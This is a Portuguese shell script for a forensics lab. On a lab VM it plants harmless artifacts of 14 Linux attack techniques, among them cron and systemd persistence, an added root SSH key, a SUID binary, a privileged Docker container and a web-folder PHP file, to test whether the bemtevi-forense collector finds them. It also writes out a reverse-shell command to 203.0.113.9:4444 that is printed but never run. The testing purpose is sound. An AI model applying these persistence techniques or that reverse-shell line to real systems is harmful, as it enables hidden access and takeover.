#!/bin/sh
# Simula, de forma INOFENSIVA, técnicas de ataque comuns em Linux para validar
# se a coleta do bemtevi-forense as revela. Todos os rastros levam o marcador
# BEMTEVI-LAB / bemtevi-lab. Desfaça tudo com limpar.sh (ou reverta o snapshot).
#
# Uso (somente em VM de laboratório, como root):
#   sudo sh simular.sh --sim-estou-no-laboratorio
set -u

if [ "${1:-}" != "--sim-estou-no-laboratorio" ]; then
  echo "Este script altera o sistema. Execute apenas em VM de laboratório:"
  echo "  sudo sh $0 --sim-estou-no-laboratorio"
  exit 1
fi
if [ "$(id -u)" -ne 0 ]; then
  echo "Execute como root."; exit 1
fi

ok()   { echo "  [ok]    $*"; }
pula() { echo "  [pulou] $*"; }

echo "== Simulando cenários (marcador BEMTEVI-LAB) =="

# L1. Persistência via cron (T1053.003)
cat > /etc/cron.d/bemtevi-lab <<'EOF'
# BEMTEVI-LAB: cenário L1 (cron)
*/30 * * * * root /bin/true bemtevi-lab-cron
EOF
chmod 644 /etc/cron.d/bemtevi-lab
ok "L1 cron em /etc/cron.d/bemtevi-lab"

# L2. Persistência via serviço systemd (T1543.002)
if command -v systemctl >/dev/null 2>&1 && [ -d /run/systemd/system ]; then
  cat > /etc/systemd/system/bemtevi-lab.service <<'EOF'
[Unit]
Description=BEMTEVI-LAB cenario L2 (servico persistente)

[Service]
ExecStart=/bin/sleep 86400

[Install]
WantedBy=multi-user.target
EOF
  systemctl daemon-reload && systemctl enable --now bemtevi-lab.service >/dev/null 2>&1
  ok "L2 serviço systemd bemtevi-lab.service ativo"
else
  pula "L2 systemd não está em uso nesta máquina"
fi

# L3. Chave SSH adicionada para acesso persistente (T1098.004)
mkdir -p /root/.ssh && chmod 700 /root/.ssh
[ -f /root/.ssh/authorized_keys ] && cp -p /root/.ssh/authorized_keys /root/.ssh/authorized_keys.bemtevi-lab.bak
# Chave pública de exemplo, sem chave privada correspondente: não dá acesso a ninguém.
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFRSSUFHRU0tTEFCLWNoYXZlLWZhbHNhLXNlbS11c28tcmVhbA BEMTEVI-LAB-cenario-L3" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
ok "L3 chave adicionada a /root/.ssh/authorized_keys"

# L4. Processo cujo binário foi apagado do disco (T1070.004)
# Usa uma cópia de `sleep`; se ela não se mantiver de pé (ex.: coreutils multi-call,
# que depende do nome do executável), usa uma cópia do python3.
l4_iniciar() {
  cp "$(readlink -f "$1")" /dev/shm/bemtevi-lab-implante && chmod 755 /dev/shm/bemtevi-lab-implante
  shift
  nohup /dev/shm/bemtevi-lab-implante "$@" >/dev/null 2>&1 &
  echo $! > /run/bemtevi-lab-l4.pid
  sleep 1
  kill -0 "$(cat /run/bemtevi-lab-l4.pid)" 2>/dev/null
}
if l4_iniciar "$(command -v sleep)" 86400 || \
   { command -v python3 >/dev/null 2>&1 && l4_iniciar "$(command -v python3)" -c 'import time; time.sleep(86400)'; }; then
  rm -f /dev/shm/bemtevi-lab-implante
  ok "L4 processo PID $(cat /run/bemtevi-lab-l4.pid) rodando a partir de binário apagado em /dev/shm"
else
  rm -f /dev/shm/bemtevi-lab-implante
  pula "L4 não foi possível manter o processo em execução"
fi

# L5. Porta em escuta, como backdoor (T1571)
if command -v python3 >/dev/null 2>&1; then
  (cd /tmp && exec nohup python3 -m http.server 4444 --bind 127.0.0.1 >/dev/null 2>&1) &
  echo $! > /run/bemtevi-lab-l5.pid
  ok "L5 serviço escutando em 127.0.0.1:4444 (PID $(cat /run/bemtevi-lab-l5.pid))"
else
  pula "L5 python3 não encontrado"
fi

# L6. Conta local nova com privilégio (T1136.001)
if ! id labbemtevi >/dev/null 2>&1; then
  useradd -m -c "BEMTEVI-LAB cenario L6" -s /bin/bash labbemtevi
  for g in sudo wheel; do getent group "$g" >/dev/null && usermod -aG "$g" labbemtevi; done
  passwd -l labbemtevi >/dev/null 2>&1
fi
ok "L6 conta labbemtevi criada (bloqueada para login) e adicionada a sudo/wheel"

# L7. Ferramenta deixada em diretório temporário oculto (T1074.001)
mkdir -p /tmp/.bemtevi-lab
printf '#!/bin/sh\n# BEMTEVI-LAB cenario L7\necho inofensivo\n' > /tmp/.bemtevi-lab/payload.sh
chmod 755 /tmp/.bemtevi-lab/payload.sh
ok "L7 arquivo /tmp/.bemtevi-lab/payload.sh"

# L8. Binário SUID plantado (T1548.001). Usa uma cópia de `id`, que é inofensiva.
cp "$(command -v id)" /var/tmp/bemtevi-lab-suid
chmod 4755 /var/tmp/bemtevi-lab-suid
ok "L8 binário SUID /var/tmp/bemtevi-lab-suid"

# L9. Evento de autenticação suspeito nos logs (T1110)
for i in 1 2 3; do
  logger -p auth.warning -t sshd "BEMTEVI-LAB Failed password for invalid user admin from 203.0.113.50 port 5555$i ssh2"
done
ok "L9 3 eventos de falha de login registrados no log de autenticação"

# L10. Download de ferramenta pelo navegador (T1105): histórico do Firefox da conta labbemtevi
aqui="$(cd "$(dirname "$0")" && pwd)"
if command -v python3 >/dev/null 2>&1 && [ -d /home/labbemtevi ]; then
  perfil=/home/labbemtevi/.mozilla/firefox/bemtevi-lab.default
  if python3 "$aqui/../gerar_historico.py" --firefox "$perfil/places.sqlite" --wal \
       --destino /home/labbemtevi/Downloads/ferramenta-lab.sh >/dev/null; then
    chown -R labbemtevi: /home/labbemtevi/.mozilla 2>/dev/null
    ok "L10 histórico do Firefox com download de ferramenta-lab.sh em $perfil"
  else
    pula "L10 não foi possível criar o histórico (python3 sem o módulo sqlite3?)"
  fi
else
  pula "L10 python3 ou a conta labbemtevi não estão disponíveis"
fi

# L11. Contêiner privilegiado com a raiz da máquina montada (T1611). O contêiner é só criado,
# a partir de uma imagem vazia feita na hora: nada é baixado nem executado.
if command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; then
  docker rm -f bemtevi-lab >/dev/null 2>&1
  if tar -c -f - -T /dev/null | docker import - bemtevi-lab:vazia >/dev/null 2>&1 &&
     docker create --name bemtevi-lab --privileged -v /:/hospedeiro bemtevi-lab:vazia /bemtevi-lab >/dev/null 2>&1; then
    ok "L11 contêiner bemtevi-lab criado em modo privilegiado com / montada"
  else
    pula "L11 não foi possível criar o contêiner"
  fi
else
  pula "L11 Docker não está disponível"
fi

# L12. Comando suspeito registrado pelo auditd (T1027): regra de auditoria para execve e um
# comando inofensivo que decodifica Base64.
if command -v auditctl >/dev/null 2>&1 && auditctl -a always,exit -F arch=b64 -S execve -k bemtevi-lab >/dev/null 2>&1; then
  sh -c 'echo VFJJQUdFTS1MQUI= | base64 -d >/dev/null'
  sleep 1
  auditctl -d always,exit -F arch=b64 -S execve -k bemtevi-lab >/dev/null 2>&1
  ok "L12 auditd registrou 'base64 -d' com a chave bemtevi-lab"
else
  pula "L12 auditd não está disponível (instale o pacote auditd para este cenário)"
fi

# L13. Script deixado na pasta do site (T1505.003). O arquivo só imprime um texto.
if [ ! -d /var/www/html ]; then
  mkdir -p /var/www/html && : > /var/www/html/.bemtevi-lab-criada
fi
printf '<?php /* BEMTEVI-LAB cenario L13 */ echo "inofensivo"; ?>\n' > /var/www/html/bemtevi-lab.php
ok "L13 script /var/www/html/bemtevi-lab.php"

# L14. Cron que chama um script de nome inocente e um arquivo de pasta temporária (T1053.003).
# A linha do agendamento não tem nada de suspeito; o conteúdo do script, sim. O horário é
# 30 de fevereiro, que não existe: o cron nunca executa. O script só imprime um texto.
cat > /usr/local/bin/bemtevi-lab-atualiza.sh <<'EOF'
#!/bin/sh
# BEMTEVI-LAB cenario L14: a linha abaixo so imprime o texto de um shell reverso.
echo "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1" > /dev/null
EOF
chmod 755 /usr/local/bin/bemtevi-lab-atualiza.sh
cat > /etc/cron.d/bemtevi-lab-script <<'EOF'
# BEMTEVI-LAB: cenário L14 (cron que chama script)
0 0 30 2 * root /usr/local/bin/bemtevi-lab-atualiza.sh >/dev/null 2>&1
0 0 30 2 * root sh /tmp/.bemtevi-lab/payload.sh
EOF
chmod 644 /etc/cron.d/bemtevi-lab-script
ok "L14 cron /etc/cron.d/bemtevi-lab-script chama /usr/local/bin/bemtevi-lab-atualiza.sh"

echo
echo "Pronto. Agora rode a coleta (perfil completo) e depois: python3 lab/conferir.py <coleta.zip>"
